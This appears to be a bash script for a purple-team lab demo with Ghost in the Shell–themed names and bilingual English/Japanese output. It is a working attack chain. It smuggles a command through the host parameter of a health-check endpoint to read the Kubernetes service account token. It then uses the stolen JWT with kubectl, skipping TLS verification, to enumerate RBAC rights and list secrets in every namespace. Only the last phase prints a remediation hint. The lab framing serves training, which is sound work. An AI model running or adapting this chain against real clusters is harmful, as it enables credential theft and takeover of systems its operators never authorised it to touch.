#!/usr/bin/env bash
# ==============================================================================
# Operation: Section-9-Override — Automated Red/Purple Team Demo Runner
# オペレーション：セクション9・オーバーライド — 自動レッド/パープルチーム演習スクリプト
# ==============================================================================

TARGET_IP="${1:-192.168.1.168}"
API_PORT="30888"
K3S_PORT="6443"

echo "=================================================================="
echo "🛡️  OPERATION: SECTION-9-OVERRIDE | Target: $TARGET_IP"
echo "🛡️  オペレーション：セクション9・オーバーライド | 標的: $TARGET_IP"
echo "=================================================================="

# Phase 1 & 2: Command Injection & ServiceAccount JWT Exfiltration
echo -e "\n[Phase 1-2] Exploiting /api/v1/health RCE & Extracting K8s JWT Token..."
echo "[フェーズ 1-2] /api/v1/health のRCEを悪用し、K8s JWTトークンを窃取中..."
SA_TOKEN=$(curl -sG "http://$TARGET_IP:$API_PORT/api/v1/health" \
  --data-urlencode "host=127.0.0.1; cat /var/run/secrets/kubernetes.io/serviceaccount/token" \

  | jq -r .diagnostic_output | tail -n 1)

if [[ -z "$SA_TOKEN" || "$SA_TOKEN" == "null" ]]; then
  echo "❌ Failed to retrieve ServiceAccount token. Ensure target node is online."
  exit 1
fi
echo "✅ Captured JWT Token: ${SA_TOKEN:0:45}..."

# Phase 3: RBAC Enumeration & Secret Harvesting
echo -e "\n[Phase 3] Enumerating Kubernetes RBAC Permissions (Port $K3S_PORT)..."
echo "[フェーズ 3] Kubernetes RBAC権限の列挙を実行中..."
kubectl --server="https://$TARGET_IP:$K3S_PORT" --insecure-skip-tls-verify \
  --token="$SA_TOKEN" auth can-i --list | head -n 15

echo -e "\n[Phase 3] Listing Cluster Secrets Across All Namespaces..."
echo "[フェーズ 3] 全名前空間のクラスターシークレットを一覧取得中..."
kubectl --server="https://$TARGET_IP:$K3S_PORT" --insecure-skip-tls-verify \
  --token="$SA_TOKEN" get secrets -A

# Phase 4: Purple Team Validation Check
echo -e "\n[Phase 4] Purple Team Remediation Status:"
echo "[フェーズ 4] パープルチーム堅牢化ステータス:"
echo "👉 Apply 04-aramaki-hardening/serano-hardened-rbac.yaml & delete laughingman-debug-binding on target node to revoke cluster-wide access."
echo "=================================================================="
